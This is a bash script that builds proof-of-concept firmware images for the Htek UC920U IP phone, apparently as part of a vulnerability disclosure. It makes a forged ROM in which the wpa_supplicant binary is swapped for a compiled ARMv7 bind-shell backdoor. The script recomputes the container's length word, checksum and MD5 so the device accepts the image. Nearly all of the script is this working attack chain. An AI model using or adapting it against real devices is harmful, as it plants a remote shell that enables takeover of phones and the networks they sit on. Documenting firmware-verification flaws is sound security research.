#!/usr/bin/env bash
# B15-26 - Htek UC920U fw920U 2.42.6.7.123: build the PoC containers from the vendor image.
#
#   build_poc.sh <work_dir>
#
# <work_dir> must already hold the unpacked vendor image (see emu/extract.py):
#   fw/920U/fw920U.rom, parts/RES_COM.zip ...
# Produces in <work_dir>/poc:
#   tampered.rom        one payload byte flipped, header untouched        -> rejected (checksum)
#   tampered_sumfix.rom same byte flipped, only the 16-bit sum rebalanced -> rejected (MD5)
#   forged.rom          RES_COM.zip with overlay/wpa_supplicant replaced by the PoC bind shell,
#                       container rebuilt and length word / checksum / MD5 recomputed with the
#                       public, key-less rules of the format                   -> accepted
set -eu
work=$(cd "$1" && pwd)          # absolute: the script changes directory while repacking the archive
here=$(cd "$(dirname "$0")" && pwd)
export PATH=$HOME/.conda/envs/iotverify/bin:$PATH
py=$HOME/.conda/envs/iotverify/bin/python
rom=$work/fw/920U/fw920U.rom
out=$work/poc
rm -rf "$out"; mkdir -p "$out/res"

echo "== 1. PoC payload (freestanding ARMv7 bind shell) replaces overlay/wpa_supplicant"
/usr/bin/clang --target=armv7-linux-gnueabi -nostdlib -static -ffreestanding -O2 -fno-stack-protector -fuse-ld=lld \
      -fno-builtin -Wl,-e,_start -o "$out/overlay_wpa_supplicant" "$here/backdoor_bindshell.c"
file "$out/overlay_wpa_supplicant" | sed 's|.*: |   |'

echo "== 2. rebuild RES_COM.zip (7z archive) with the replaced overlay binary"
7z x -so "$work/parts/RES_COM.zip" overlay/wpa_supplicant > "$out/wpa_supplicant.orig"
( cd "$out/res" && 7z x -y "$work/parts/RES_COM.zip" > /dev/null )
echo "   vendor  overlay/wpa_supplicant: $(stat -c %s "$out/wpa_supplicant.orig") bytes, sha256 $(sha256sum < "$out/wpa_supplicant.orig" | cut -c1-32)"
cp "$out/overlay_wpa_supplicant" "$out/res/overlay/wpa_supplicant"
echo "   PoC     overlay/wpa_supplicant: $(stat -c %s "$out/res/overlay/wpa_supplicant") bytes, sha256 $(sha256sum < "$out/res/overlay/wpa_supplicant" | cut -c1-32)"
( cd "$out/res" && 7z a -t7z -mx=5 -m0=BCJ ../RES_COM.zip . > /dev/null )
echo "   rebuilt RES_COM.zip: $(stat -c %s "$out/RES_COM.zip") bytes"

echo "== 3. tampered.rom: flip one payload byte, keep the vendor header"
$py -I "$here/emu/romtool.py" flip "$rom" "$out/tampered.rom" 0x700000

echo "== 4. tampered_sumfix.rom: same byte flipped, only the 16-bit sum rebalanced"
$py -I "$here/emu/romtool.py" rechecksum "$out/tampered.rom" "$out/tampered_sumfix.rom"

echo "== 5. forged.rom: replaced member + recomputed length word / checksum / MD5"
$py -I "$here/emu/romtool.py" forge "$rom" "$out/forged.rom" "RES_COM.zip=$out/RES_COM.zip"
